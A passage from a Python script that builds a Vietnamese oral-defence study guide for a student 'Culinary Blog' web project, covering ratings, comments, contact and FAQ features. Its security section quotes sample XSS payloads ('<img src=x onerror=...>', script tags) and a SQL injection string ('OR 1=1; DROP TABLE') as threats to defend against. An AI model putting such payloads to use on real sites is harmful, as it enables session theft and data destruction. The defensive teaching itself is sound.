             "– Bước 1 (Thiết kế Entity & Ràng buộc Unique trong Domain/Infrastructure): Tạo thực thể RecipeRating kế thừa BaseEntity gồm: RecipeId (Guid), UserId (string), Score (int, ràng buộc từ 1 đến 5). Trong CulinaryBlogDbContext, cấu hình Unique Composite Index trên cặp (RecipeId, UserId): entity.HasIndex(x => new { x.RecipeId, x.UserId }).IsUnique() để đảm bảo mỗi người dùng chỉ được đánh giá 1 lần cho 1 món ăn (nếu đánh giá lại sẽ cập nhật điểm số cũ). Đồng thời thêm 2 cột AverageRating (double) và RatingCount (int) vào bảng Recipes để đọc nhanh mà không cần tính AVG() mỗi lần hiển thị danh sách.\n"
             "– Bước 2 (Tầng Application – CQRS Command & FluentValidation): Tạo RateRecipeCommand(Guid RecipeId, int Score) và RateRecipeCommandValidator (kiểm tra ScoreInclusiveBetween(1, 5)). Trong RateRecipeCommandHandler, lấy UserId từ ICurrentUserService: kiểm tra nếu đã có bản ghi (RecipeId, UserId) thì cập nhật Score, nếu chưa có thì thêm mới; sau đó tính lại điểm trung bình mới của Recipe và gọi SaveChangesAsync() trong cùng một giao tác.\n"
             "– Bước 3 (Tầng API – Minimal API Endpoint): Mở endpoint POST /api/v1/recipes/{id:guid}/ratings trong RecipeEndpoints.cs, gắn .RequireAuthorization(RecipeAuthorizationPolicies.AuthenticatedUser) (chỉ người dùng đã đăng nhập mới được chấm sao và có thể chặn tác giả tự chấm sao bài của chính mình).\n"
             "– Bước 4 (Xóa Cache Redis): Gọi _cacheService.RemoveByPrefixAsync(\"recipes\") để danh sách món ăn cập nhật điểm số mới.\n"
             "– Bước 5 (Tầng Frontend): Kết nối sự kiện chọn sao trong CommentSection.tsx với một useMutation của TanStack Query gọi POST /api/v1/recipes/{id}/ratings và gọi queryClient.invalidateQueries({ queryKey: [RECIPE_DETAIL_QUERY_KEY, recipeId] })."),
            ("Ưu điểm & Nhược điểm của thiết kế này: ",
             "– Ưu điểm: Nhờ ràng buộc Unique Index (RecipeId, UserId) dưới PostgreSQL và lưu sẵn cột AverageRating/RatingCount trên bảng Recipes, việc đọc danh sách 55+ món ăn và sắp xếp theo 'Đánh giá cao nhất' (?sort=-averageRating) diễn ra cực nhanh mà không tốn phép JOIN/GROUP BY nặng nề.\n"
             "– Nhược điểm: Khi có lượt đánh giá mới cần cập nhật lại cột AverageRating trên bảng Recipes (nhưng tần suất đọc lớn hơn tần suất đánh giá rất nhiều nên đây là đánh đổi rất có lợi).")
        ],
        [
            "[Tham chiếu hiện có: culinary-blog/src/frontend/src/components/comments/CommentSection.tsx – Giao diện chọn 1-5 sao (dòng 104–133)]",
            "[Tham chiếu hiện có: culinary-blog/src/backend/src/CulinaryBlog.Application/Common/DTOs/RecipeSummaryDto.cs – Thuộc tính AverageRating và ReviewCount]"
        ]
    )

    # PHẦN III - CÂU 6
    add_question_block(
        doc,
        "Câu 6 (Phần III): Để bổ sung module cho phép người dùng bình luận một công thức món ăn, bạn cần làm những gì?",
        [
            ("Hiện trạng đã có trong mã nguồn dự án: ",
             "Dự án đã có sẵn DTO CommentDto ở cả Backend (CulinaryBlog.Application/Common/DTOs/CommentDto.cs) và Frontend (src/types/comment.dto.ts), cùng giao diện hoàn chỉnh tại src/components/comments/CommentSection.tsx và dịch vụ mô phỏng src/services/commentService.ts. Để hoàn thiện module Bình luận kết nối đầy đủ xuống Backend PostgreSQL, ta thực hiện các công việc sau:"),
            ("Các bước thực hiện chi tiết theo kiến trúc Clean Architecture của dự án: ",
             "– Bước 1 (Domain Layer): Tạo thực thể RecipeComment kế thừa BaseEntity trong CulinaryBlog.Domain/Entities/ gồm: RecipeId (Guid), UserId (string), Content (string, tối đa 1000 ký tự), Rating (int? 1–5), ParentCommentId (Guid? – hỗ trợ trả lời bình luận lồng nhau nếu cần), LikesCount (int). Nhờ kế thừa BaseEntity, thực thể này tự động được hưởng cơ chế Xóa mềm (SoftDeleteInterceptor) và Ghi nhật ký kiểm toán (AuditLogInterceptor) sẵn có của hệ thống!\n"
             "– Bước 2 (Infrastructure Layer): Khai báo DbSet<RecipeComment> RecipeComments trong CulinaryBlogDbContext.cs, cấu hình khóa ngoại tới bảng Recipes và AspNetUsers, đánh Index trên cột (RecipeId, CreatedAt) và tạo EF Core Migration.\n"
             "– Bước 3 (Application Layer – CQRS & Validation): "
             "+ Tạo GetRecipeCommentsQuery(Guid RecipeId, int Page, int PageSize) trả về PaginatedResult<CommentDto> (join lấy DisplayName và AvatarUrl của người bình luận với AsNoTracking).\n"
             "+ Tạo CreateRecipeCommentCommand(Guid RecipeId, string Content, int Rating) kèm CreateRecipeCommentCommandValidator (kiểm tra Content không rỗng, <= 1000 ký tự, lọc từ ngữ vi phạm).\n"
             "+ Tạo DeleteRecipeCommentCommand(Guid CommentId) áp dụng Resource-based Authorization: chỉ chủ nhân bình luận đó, chủ nhân công thức hoặc Admin mới được phép xóa.\n"
             "– Bước 4 (API Layer): Tạo file RecipeCommentsEndpoints.cs định nghĩa các route: GET /api/v1/recipes/{id:guid}/comments (AllowAnonymous), POST /api/v1/recipes/{id:guid}/comments (RequireAuthorization + Rate Limiting chống spam bình luận), và DELETE /api/v1/recipes/{id:guid}/comments/{commentId:guid}.\n"
             "– Bước 5 (Frontend Layer): Trong src/services/commentService.ts và CommentSection.tsx, thay hàm lưu bộ nhớ cục bộ bằng lời gọi apiClient.get và apiClient.post tới các endpoints trên, kết hợp TanStack Query để tự động làm mới danh sách bình luận sau khi đăng."),
            ("Ưu điểm & Nhược điểm: ",
             "– Ưu điểm: Tận dụng ngay hạ tầng JWT Auth, SoftDeleteInterceptor, AuditLogInterceptor, GlobalExceptionHandler (RFC 7807) và giao diện CommentSection.tsx đã có sẵn của dự án.\n"
             "– Nhược điểm: Cần kết hợp nghiêm ngặt các biện pháp chống XSS và Rate Limiting (sẽ phân tích chi tiết ở Câu 9) vì đây là nơi người dùng nhập văn bản tự do hiển thị công khai.")
        ],
        [
            "[Tham chiếu hiện có: culinary-blog/src/backend/src/CulinaryBlog.Application/Common/DTOs/CommentDto.cs]",
            "[Tham chiếu hiện có: culinary-blog/src/frontend/src/components/comments/CommentSection.tsx & src/services/commentService.ts]"
        ]
    )

    # PHẦN III - CÂU 7
    add_question_block(
        doc,
        "Câu 7 (Phần III): Chủ kênh muốn tạo thêm trang Liên hệ để hiển thị thông tin liên hệ cửa hàng/công ty và cho phép người dùng nhập nội dung vào một form để liên hệ, trao đổi với chủ kênh. Hãy cho biết những công việc cần thực hiện.",
        [
            ("Tổng quan các công việc cần thực hiện (chia theo Frontend, Backend và Bảo mật): ",
             "Để xây dựng trang Liên hệ (/contact) đồng bộ với phong cách thiết kế và kiến trúc của Culinary Blog, nhóm cần thực hiện 4 nhóm công việc chính:"),
            ("1. Công việc ở tầng Cơ sở dữ liệu & Domain (Backend): ",
             "– Tạo thực thể ContactMessage (hoặc FeedbackTicket) kế thừa BaseEntity trong CulinaryBlog.Domain/Entities/ gồm các trường: FullName (max 150), Email (max 150), PhoneNumber (max 20, tùy chọn), Subject (Chủ đề liên hệ: Hợp tác quảng cáo, Góp ý công thức, Báo lỗi kỹ thuật...), Message (max 2000), Status (enum: New, InProgress, Resolved), AdminNote (ghi chú xử lý của Admin).\n"
             "– Thêm DbSet<ContactMessage> vào CulinaryBlogDbContext.cs và tạo bản Migration cập nhật PostgreSQL."),
            ("2. Công việc ở tầng Application & Minimal API (Backend): ",
             "– Tạo SubmitContactMessageCommand kèm FluentValidation (kiểm tra FullName, định dạng Email hợp lệ, độ dài Subject và Message).\n"
             "– Tạo ContactEndpoints.cs đăng ký:\n"
             "+ POST /api/v1/contacts (AllowAnonymous để cả khách vãng lai cũng gửi được liên hệ, nhưng bắt buộc gắn .RequireRateLimiting(\"login-policy\") hoặc policy riêng giới hạn 3–5 lần gửi/phút theo IP để chống bot spam).\n"
             "+ GET /api/v1/contacts và PATCH /api/v1/contacts/{id:guid}/status gắn .RequireAuthorization(\"AdminOnly\") để Quản trị viên xem và đánh dấu đã phản hồi khách hàng."),
            ("3. Công việc ở tầng Giao diện Người dùng (Frontend Next.js 16): ",
             "– Tạo trang src/app/(main)/contact/page.tsx gồm 2 cột:\n"
             "+ Cột trái (Server Component / Thông tin tĩnh): Hiển thị thông tin Ban biên tập Culinary Blog, địa chỉ văn phòng/studio ẩm thực, hotline, email hỗ trợ, giờ làm việc và bản đồ Google Maps nhúng (iframe).\n"
             "+ Cột phải (Client Component ContactForm.tsx): Xây dựng form bằng React Hook Form + Zod Schema (họ tên, email, chủ đề, nội dung), tự động điền sẵn tên và email nếu người dùng đã đăng nhập (lấy từ useAuthStore / useSession), gửi request qua apiClient.post('/api/v1/contacts') và hiển thị thông báo Toast thành công qua useUIStore.\n"
             "– Bổ sung link 'Liên hệ' vào thanh điều hướng Header.tsx và Footer.tsx, đồng thời thêm mục 'Hộp thư liên hệ' trong Dashboard của Admin."),
            ("Ưu điểm & Nhược điểm: ",
             "– Ưu điểm: Vừa lưu trữ toàn bộ lịch sử liên hệ trong PostgreSQL để Admin theo dõi trạng thái xử lý (New -> Resolved), vừa có thể kết hợp gửi email thông báo cho chủ kênh.\n"
             "– Nhược điểm: Vì form mở công khai (AllowAnonymous) nên dễ bị bot tự động quét và gửi thư rác nếu không gắn Rate Limiting hoặc Honeypot/CAPTCHA.")
        ],
        [
            "[Tham chiếu vị trí tích hợp: culinary-blog/src/frontend/src/components/layout/Header.tsx & Footer.tsx]",
            "[Tham chiếu cơ chế Rate Limiting tái sử dụng: culinary-blog/src/backend/src/CulinaryBlog.API/Extensions/RateLimitingExtensions.cs]"
        ]
    )

    # PHẦN III - CÂU 8
    add_question_block(
        doc,
        "Câu 8 (Phần III): Bạn hãy nêu các bước thực hiện để bổ sung tính năng: Câu hỏi thường gặp.",
        [
            ("Phân tích bài toán Tính năng Câu hỏi thường gặp (FAQ - Frequently Asked Questions): ",
             "Trang Câu hỏi thường gặp (/faq) giúp giải đáp nhanh các thắc mắc của người dùng (như: Làm sao để trở thành Đầu bếp Author trên Culinary Blog? Quy chuẩn ảnh tải lên là gì? Cách sử dụng chế độ nấu ăn Cooking Mode và bộ quy đổi khẩu phần?). Có 2 cấp độ triển khai (tĩnh hoặc động có quản trị Admin); để đạt điểm tối đa về kiến trúc, ta thiết kế mô hình Động có kết hợp Redis Caching và SSG/ISR trên Next.js:"),
            ("Các bước thực hiện chi tiết: ",
             "– Bước 1 (Thiết kế Entity & Database): Tạo thực thể FaqItem kế thừa BaseEntity gồm: Question (string, max 500), Answer (string, max 4000), CategoryGroup (string: 'Tài khoản & Phân quyền', 'Đăng tải công thức', 'Mẹo nấu ăn & Khẩu phần', 'Bản quyền'), OrderIndex (int – thứ tự ưu tiên hiển thị), IsPublished (bool). Cấu hình trong CulinaryBlogDbContext và bổ sung dữ liệu mẫu (Seed Data) vào RecipeDataSeeder.cs.\n"
             "– Bước 2 (Application & Caching Layer): Tạo GetPublishedFaqsQuery implement ICacheableQuery (với CacheKey = \"faqs:published\" và TTL = 30 phút). Nhờ QueryCacheBehavior sẵn có của dự án, truy vấn FAQ sẽ được phục vụ ngay từ Redis Cache mà không gây tải lên Database. Tạo thêm các Command CreateFaqCommand, UpdateFaqCommand, DeleteFaqCommand cho Admin (khi Admin sửa FAQ thì gọi _cacheService.RemoveAsync(\"faqs:published\")).\n"
             "– Bước 3 (API Layer): Tạo FaqEndpoints.cs với GET /api/v1/faqs (AllowAnonymous) và POST/PUT/DELETE /api/v1/faqs (RequireAuthorization(\"AdminOnly\")).\n"
             "– Bước 4 (Frontend Next.js 16 & SEO Structured Data): Tạo trang src/app/(main)/faq/page.tsx:\n"
             "+ Hiển thị thanh tìm kiếm nhanh câu hỏi và các thẻ nhóm chủ đề (Category Tabs).\n"
             "+ Sử dụng linh kiện đóng/mở <Accordion> (hoặc <Collapsible>) của bộ UI để khi người dùng bấm vào câu hỏi thì phần câu trả lời trượt mở mượt mà.\n"
             "+ Đặc biệt: Nhúng thẻ <script type=\"application/ld+json\"> theo chuẩn Schema.org FAQPage để Google hiển thị trực tiếp danh sách câu hỏi – trả lời của Culinary Blog ngay trên trang kết quả tìm kiếm (Rich Snippets)."),
            ("Ưu điểm & Nhược điểm: ",
             "– Ưu điểm: Tốc độ phản hồi tức thì nhờ Redis Cache + React Server Components; Admin có thể chủ động thêm/sửa câu hỏi mới từ Dashboard mà không cần lập trình viên sửa code deploy lại.\n"
             "– Nhược điểm: Tốn thêm công sức xây dựng bảng và form CRUD cho Admin so với việc chỉ viết một trang tĩnh hardcode.")
        ],
        [
            "[Tham chiếu cơ chế Caching tái sử dụng: culinary-blog/src/backend/src/CulinaryBlog.Application/Behaviors/QueryCacheBehavior.cs & Features/Categories/Queries/GetAllCategories/GetAllCategoriesQuery.cs]"
        ]
    )

    # PHẦN III - CÂU 9
    add_question_block(
        doc,
        "Câu 9 (Phần III): Hãy nêu những rủi ro bảo mật đối với các form nhập liệu chẳng hạn như Liên hệ, Bình luận. Nêu giải pháp để hạn chế các rủi ro này.",
        [
            ("5 Rủi ro bảo mật nghiêm trọng nhất đối với các Form nhập liệu công khai (Liên hệ, Bình luận, Tạo công thức) và Giải pháp phòng chống thực tế trong dự án: ",
             ""),
            ("1. Tấn công Stored XSS (Cross-Site Scripting lưu trữ): ",
             "– Rủi ro: Kẻ tấn công nhập mã độc JavaScript (ví dụ <script>...</script> hoặc <img src=x onerror=\"fetch(...)\">) vào ô Nội dung bình luận hoặc Tiểu sử (Bio). Khi nội dung này lưu vào DB và hiển thị lên trình duyệt của hàng ngàn người đọc khác, mã độc sẽ tự động chạy để đánh cắp phiên hoặc chuyển hướng trang.\n"
             "– Giải pháp hạn chế: (a) Ở Frontend React 19 / Next.js 16: Tuyệt đối chỉ render dữ liệu văn bản qua cú pháp JSX {comment.content} (React tự động HTML-escape toàn bộ ký tự <, >, &, \", '), không dùng dangerouslySetInnerHTML (hoặc nếu cần hiển thị Rich Text thì bắt buộc lọc qua thư viện DOMPurify). (b) Ở Backend: Dùng HtmlEncoder / HtmlSanitizer trước khi lưu và bật các header bảo mật Content-Security-Policy (CSP), X-Content-Type-Options: nosniff như nhóm đã cài đặt trong SecurityHeadersMiddleware.cs."),
            ("2. Tấn công Spam, DoS & Brute-Force Flooding (Gửi hàng vạn bình luận/liên hệ tự động bằng Bot): ",
             "– Rủi ro: Bot tự động gửi hàng ngàn request POST mỗi giây vào form Liên hệ hoặc Bình luận làm đầy ổ cứng Database, nghẽn băng thông hoặc treo dịch vụ gửi mail.\n"
             "– Giải pháp hạn chế: (a) Áp dụng Rate Limiting ở tầng Backend theo địa chỉ IP hoặc UserId (như dự án đã cài đặt FixedWindowLimiter và TokenBucketLimiter trong RateLimitingExtensions.cs trả về HTTP 429 Too Many Requests). (b) Trên form Frontend, bổ sung trường ẩn Honeypot (ô input ẩn bằng CSS mà người thật không thấy nhưng bot tự động điền sẽ bị chặn ngay) hoặc tích hợp xác thực chống bot."),
            ("3. Tấn công SQL Injection (SQLi) & Payload Over-size (DoS bộ nhớ): ",
             "– Rủi ro: Kẻ tấn công chèn các câu lệnh SQL độc hại (' OR 1=1; DROP TABLE...) hoặc gửi một chuỗi văn bản dài hàng chục Megabyte vào ô bình luận.\n"
             "– Giải pháp hạn chế: (a) Luôn sử dụng Parameterized Queries thông qua Entity Framework Core LINQ (hoặc FromSqlInterpolated, tuyệt đối không nối chuỗi SQL thủ công). (b) Kiểm tra độ dài nghiêm ngặt ở cả 2 đầu: Zod Schema ở Frontend và FluentValidation + [MaxLength] ở Backend (như nhóm đang áp dụng trong toàn bộ Validators và CulinaryBlogDbContext.cs)."),
            ("4. Tấn công Giả mạo danh tính / BOLA & Mass Assignment (Over-posting): ",
             "– Rủi ro: Kẻ tấn công sửa JSON body khi gửi bình luận để mạo danh UserId của Admin, hoặc tự chèn thêm các trường như \"isApproved\": true, \"role\": \"Admin\".\n"
             "– Giải pháp hạn chế: Chỉ nhận dữ liệu qua các Request DTO / Command chỉ định rõ các trường cho phép (chỉ nhận Content, Rating), còn danh tính người gửi (AuthorId / UserId) bắt buộc phải trích xuất từ JWT Claims đã xác thực trên Server thông qua ICurrentUserService (giống hệt cách nhóm xử lý tại RecipeEndpoints.cs dòng 109: command with { AuthorId = currentUserService.UserId })."),
            ("5. Tấn công CSRF (Cross-Site Request Forgery): ",
             "– Rủi ro: Trang web độc hại lợi dụng phiên đăng nhập có sẵn của người dùng để gửi ngầm một form POST xóa hoặc đăng bình luận trái ý muốn.\n"
             "– Giải pháp hạn chế: Sử dụng cơ chế xác thực qua header Authorization: Bearer <JWT> (các form HTML cross-site không thể tự gắn custom header này), kết hợp cấu hình CORS chặt chẽ chỉ cho phép Origin hợp lệ (Program.cs) và cờ SameSite=Lax/Strict cho Cookie.")
        ],
        [
            "[Tham chiếu trong dự án: culinary-blog/src/backend/src/CulinaryBlog.API/Middlewares/SecurityHeadersMiddleware.cs – Thiết lập các HTTP Security Headers chống XSS/Clickjacking]",
            "[Tham chiếu trong dự án: culinary-blog/src/backend/src/CulinaryBlog.API/Extensions/RateLimitingExtensions.cs – Cấu hình Rate Limiting chống Spam/Flood]",
            "[Tham chiếu trong dự án: culinary-blog/src/backend/src/CulinaryBlog.API/Endpoints/RecipeEndpoints.cs – Luôn lấy AuthorId từ ICurrentUserService phía Server chống mạo danh]"
        ]
    )

    # ==================== 4. NHỮNG NỘI DUNG QUAN TRỌNG CẦN GHI NHỚ KHI BẢO VỆ ====================
    doc.add_page_break()
    add_section_heading(doc, "V. NHỮNG NỘI DUNG QUAN TRỌNG CẦN GHI NHỚ KHI BẢO VỆ ĐỒ ÁN")
    add_para(doc, "Dưới đây là bảng tóm tắt các điểm cốt lõi nhất mà cả 4 thành viên trong nhóm cần nắm vững để trả lời lưu loát khi giảng viên hỏi vấn đáp trực tiếp:")

    memo_items = [
        ("1. Luồng đi của 1 Request từ Frontend xuống Database: ",
         "Next.js Component / React Hook Form -> TanStack Query / Service -> Axios Client (tự gắn X-Correlation-ID & Authorization: Bearer JWT; nếu gặp 401 tự động gọi Silent Refresh Token) -> .NET 10 Middleware Pipeline (CorrelationId -> RequestLogging -> GlobalExceptionHandler RFC 7807 -> SecurityHeaders -> CORS -> RateLimiter -> Authentication -> Authorization) -> Minimal API Endpoint -> MediatR Sender -> Pipeline Behaviors (ValidationBehavior -> QueryCacheBehavior) -> Command/Query Handler -> UnitOfWork / Repository -> EF Core DbContext (qua SoftDeleteInterceptor & AuditLogInterceptor) -> PostgreSQL 16."),
        ("2. Công thức trả lời nhanh về Bảo mật (4 lớp bảo vệ của dự án): ",
         "(1) Xác thực: JWT Access Token (15 phút, HMAC-SHA256) + Refresh Token (7 ngày, băm SHA-256 trong DB) có Token Rotation & Token Theft Detection. "
         "(2) Phân quyền: RBAC (AdminOnly, AuthorOrAdmin) + Resource-based Authorization (RecipeOwnerOrAdminHandler chống lỗ hổng BOLA). "
         "(3) Chống tấn công tự động: Rate Limiting (5 req/phút cho Login/ForgotPassword, 100 req/phút cho API chung). "
         "(4) Bảo vệ tệp tải lên: Kiểm tra kích thước <= 5MB, MIME type và đọc trực tiếp Magic Bytes trong MinioStorageService."),
        ("3. Công thức trả lời nhanh về Tối ưu Hiệu năng CSDL & Caching: ",
         "(1) Dùng AsNoTracking() cho toàn bộ truy vấn đọc (giảm chi phí Change Tracker). "
         "(2) Dùng AsSplitQuery() khi Include đồng thời Steps, Ingredients, Images để chống Cartesian Explosion. "
         "(3) Dùng Mapster ProjectToSummary() để chỉ SELECT đúng các cột cần thiết cho thẻ món ăn. "
         "(4) Dùng cột tính toán SearchVector với to_tsvector('simple', unaccent(...)) và chỉ mục GIN Index cho Full-Text Search tiếng Việt. "
         "(5) Dùng Redis Distributed Cache (IDistributedCache) qua QueryCacheBehavior cho dữ liệu ít biến động như danh sách 12 Categories."),
        ("4. Số liệu thực tế của dự án cần nhớ chính xác: ",
         "– Kiến trúc: 4 tầng Clean Architecture (.NET 10) + Next.js 16.3.5 App Router.\n"
         "– Dữ liệu thực tế đã nạp: 12 Chuyên mục (Categories) và 55 Công thức món ăn Việt Nam (Recipes), mỗi món có 5–7 nguyên liệu, 4 bước nấu kèm hẹn giờ & hình ảnh, và đủ 6 chỉ số dinh dưỡng.\n"
         "– Kiểm thử tự động: 71 bài test Backend đạt 100% Passed (24 Unit Tests + 47 Integration Tests).")
    ]
    for b_prefix, b_text in memo_items:
        add_bullet(doc, b_prefix, b_text)

    # ==================== 5. NHỮNG HẠN CHẾ VÀ CHỨC NĂNG CHƯA HOÀN THIỆN CỦA DỰ ÁN ====================
    add_section_heading(doc, "VI. NHỮNG HẠN CHẾ VÀ HƯỚNG PHÁT TRIỂN TIẾP THEO CỦA DỰ ÁN")
    add_para(doc, "Khi giảng viên hỏi về những điểm hạn chế của đồ án hiện tại, nhóm trình bày thẳng thắn và cầu thị theo 4 điểm sau:")

    limitations = [
        ("1. Đồng bộ hóa lưu trữ Bình luận & Đánh giá sao xuống Backend PostgreSQL: ",
         "Hiện tại giao diện Bình luận & Đánh giá 1–5 sao (CommentSection.tsx) mới lưu trữ ở tầng dịch vụ phía Client (commentService.ts). Hướng hoàn thiện là bổ sung bảng RecipeComments và RecipeRatings vào CulinaryBlogDbContext cùng các API endpoints tương ứng như đã trình bày tại Phần III – Câu 5 và Câu 6."),
        ("2. Mở rộng API Endpoints cho tính năng Yêu thích (Favorites) và Bộ sưu tập (Collections): ",
         "Tầng Domain và Infrastructure (CulinaryBlogDbContext.cs) đã có sẵn các bảng RecipeFavorites, RecipeCollections và RecipeCollectionItems, đồng thời giao diện đã có nút Bookmark trên thẻ món ăn. Bước tiếp theo là bổ sung các Command/Query Handlers và Minimal API Endpoints (/api/v1/favorites, /api/v1/collections) để đồng bộ danh sách món ăn yêu thích của người dùng giữa nhiều thiết bị."),
        ("3. Tích hợp dịch vụ gửi Email thực tế (SMTP / SendGrid) và Hàng đợi bền vững: ",
         "Luồng Quên mật khẩu (/forgot-password) đã hoàn thiện toàn bộ thuật toán sinh và xác thực token HMAC-SHA256 chống dò quét tài khoản, nhưng hiện đang trả token trực tiếp phục vụ môi trường phát triển và kiểm thử tự động. Khi đưa lên môi trường Production thực tế cần kết nối với dịch vụ SMTP/SendGrid qua Background Worker."),
        ("4. Xử lý co giãn kích thước ảnh tự động (Image Resizing Pipeline): ",
         "Bảng RecipeImages đã thiết kế sẵn 3 cột OriginalUrl, MediumUrl và ThumbnailUrl. Hiện tại hệ thống lưu ảnh gốc kiểm tra Magic Bytes lên MinIO S3 và tận dụng bộ tối ưu ảnh tự động của Next.js <Image> (AVIF/WebP). Trong tương lai có thể tích hợp thêm thư viện ImageSharp chạy trong Background Job để tự cắt ảnh Thumbnail/Medium ngay khi upload lên MinIO.")
    ]
    for l_prefix, l_text in limitations:
        add_bullet(doc, l_prefix, l_text)


if __name__ == "__main__":
    doc = create_document()
    build_cover_and_intro(doc)
    build_part1_q1_to_q10(doc)
    build_part1_q11_to_q20(doc)
    build_part2(doc)
    build_part3_and_conclusion(doc)

    output_paths = [
        r"D:\PTUDWEBNC_Nhom14\ON_TAP_CAU_HOI_BAO_VE_PTUDWEBNC.docx",
        r"C:\Users\admin\.gemini\antigravity\worktrees\culinary-blog\update_branch_main\ON_TAP_CAU_HOI_BAO_VE_PTUDWEBNC.docx",
        r"C:\Users\admin\.gemini\antigravity\brain\9b9cdd9e-8704-4d25-b492-42f59b703114\ON_TAP_CAU_HOI_BAO_VE_PTUDWEBNC.docx"
    ]

    doc.save(output_paths[0])
    print(f"Saved master review document to: {output_paths[0]}")

    for extra_path in output_paths[1:]:
        try:
            os.makedirs(os.path.dirname(extra_path), exist_ok=True)
            shutil.copy2(output_paths[0], extra_path)
            print(f"Copied review document to: {extra_path}")
        except Exception as ex:
            print(f"Could not copy to {extra_path}: {ex}")
